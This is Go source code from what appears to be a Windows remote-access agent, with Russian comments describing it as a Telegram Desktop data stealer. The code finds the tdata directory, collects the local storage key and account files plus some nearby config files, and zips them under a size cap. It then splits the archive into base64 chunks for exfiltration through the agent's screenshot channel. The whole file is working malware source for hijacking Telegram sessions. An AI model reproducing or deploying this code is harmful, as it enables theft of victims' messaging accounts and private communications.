//go:build windows

package agent

// Стилер данных Telegram Desktop: находит tdata, отбирает ключевые файлы (ключ локального
// хранилища + аккаунты), пакует в zip и отправляет частями, как скриншот.

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"time"
)

// stealMax — потолок размера сборов стилеров (МиБ-конфиг задаёт значение).
var stealMax = func() *atomic.Int64 { v := &atomic.Int64{}; v.Store(200 << 20); return v }()

// tdataCandidates — куда кладёт Telegram Desktop (установленная и переносная).
func tdataCandidates() []string {
	var out []string
	for _, env := range []string{"APPDATA", "LOCALAPPDATA"} {
		if base := os.Getenv(env); base != "" {
			out = append(out, filepath.Join(base, "Telegram Desktop", "tdata"))
			out = append(out, filepath.Join(base, "TelegramDesktop", "tdata"))
		}
	}
	if up := os.Getenv("USERPROFILE"); up != "" {
		out = append(out,
			filepath.Join(up, "Desktop", "Telegram Desktop", "tdata"),
			filepath.Join(up, "Downloads", "Telegram Desktop", "tdata"),
			filepath.Join(up, "AppData", "Roaming", "Telegram Desktop", "tdata"),
			filepath.Join(up, "AppData", "Roaming", "TelegramDesktop", "tdata"),
		)
	}
	return out
}

// isHexName — имена ключей в tdata: "key_datas" и 16-символьные hex.
func isHexName(n string) bool {
	if len(n) != 16 {
		return false
	}
	for _, c := range n {
		if !strings.ContainsRune("0123456789abcdefABCDEF", c) {
			return false
		}
	}
	return true
}

// tdataFiles — отобранные файлы (обязательные + аккаунты).
func tdataFiles(dir string) ([]string, error) {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil, err
	}
	var out []string
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		n := e.Name()
		switch {
		case n == "key_datas", n == "key_datas_enc", isHexName(n):
			out = append(out, filepath.Join(dir, n))
		}
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("в %s нет ключей tdata", dir)
	}
	return out, nil
}

// findTdata — первый каталог с ключами.
func findTdata() (string, []string) {
	for _, dir := range tdataCandidates() {
		if st, err := os.Stat(dir); err != nil || !st.IsDir() {
			continue
		}
		if files, err := tdataFiles(dir); err == nil {
			return dir, files
		}
	}
	return "", nil
}

// zipTdata — zip с сохранением относительных путей (папка-корень сокращается).
func zipTdata(dir string, files []string) ([]byte, error) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	now := time.Now()
	var total int64
	for _, f := range files {
		if total > stealMax.Load() {
			break
		}
		rel, err := filepath.Rel(dir, f)
		if err != nil {
			continue
		}
		w, err := zw.CreateHeader(&zip.FileHeader{Name: filepath.ToSlash(rel), Method: zip.Deflate, Modified: now})
		if err != nil {
			continue
		}
		raw, err := os.ReadFile(f)
		if err != nil {
			continue
		}
		total += int64(len(raw))
		_, _ = w.Write(raw)
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

// stealTdata — сбор; части как у снимка экрана (мета + base64-куски).
func stealTdata(withExtras bool) ([]string, error) {
	dir, files := findTdata()
	if dir == "" {
		return nil, fmt.Errorf("tdata не найдена")
	}
	if withExtras {
		files = append(files, extrasNear(dir)...)
	}
	data, err := zipTdata(dir, files)
	if err != nil {
		return nil, err
	}
	const part = 4 << 20
	meta, _ := json.Marshal(map[string]any{"name": "tdata.zip", "dir": dir, "files": len(files), "size": len(data)})
	parts := []string{string(meta)}
	for i := 0; i < len(data); i += part {
		end := i + part
		if end > len(data) {
			end = len(data)
		}
		parts = append(parts, base64.StdEncoding.EncodeToString(data[i:end]))
	}
	return parts, nil
}

// extrasNear — файлы рядом с tdata (конфиг/краткие сведения), вне самого каталога.
func extrasNear(dir string) []string {
	root := filepath.Dir(dir)
	var out []string
	for _, name := range []string{"usertag", "settingss", "tgcloud", "log.txt"} {
		p := filepath.Join(root, name)
		if st, err := os.Stat(p); err == nil && !st.IsDir() && st.Size() < 2<<20 {
			out = append(out, p)
		}
	}
	return out
}
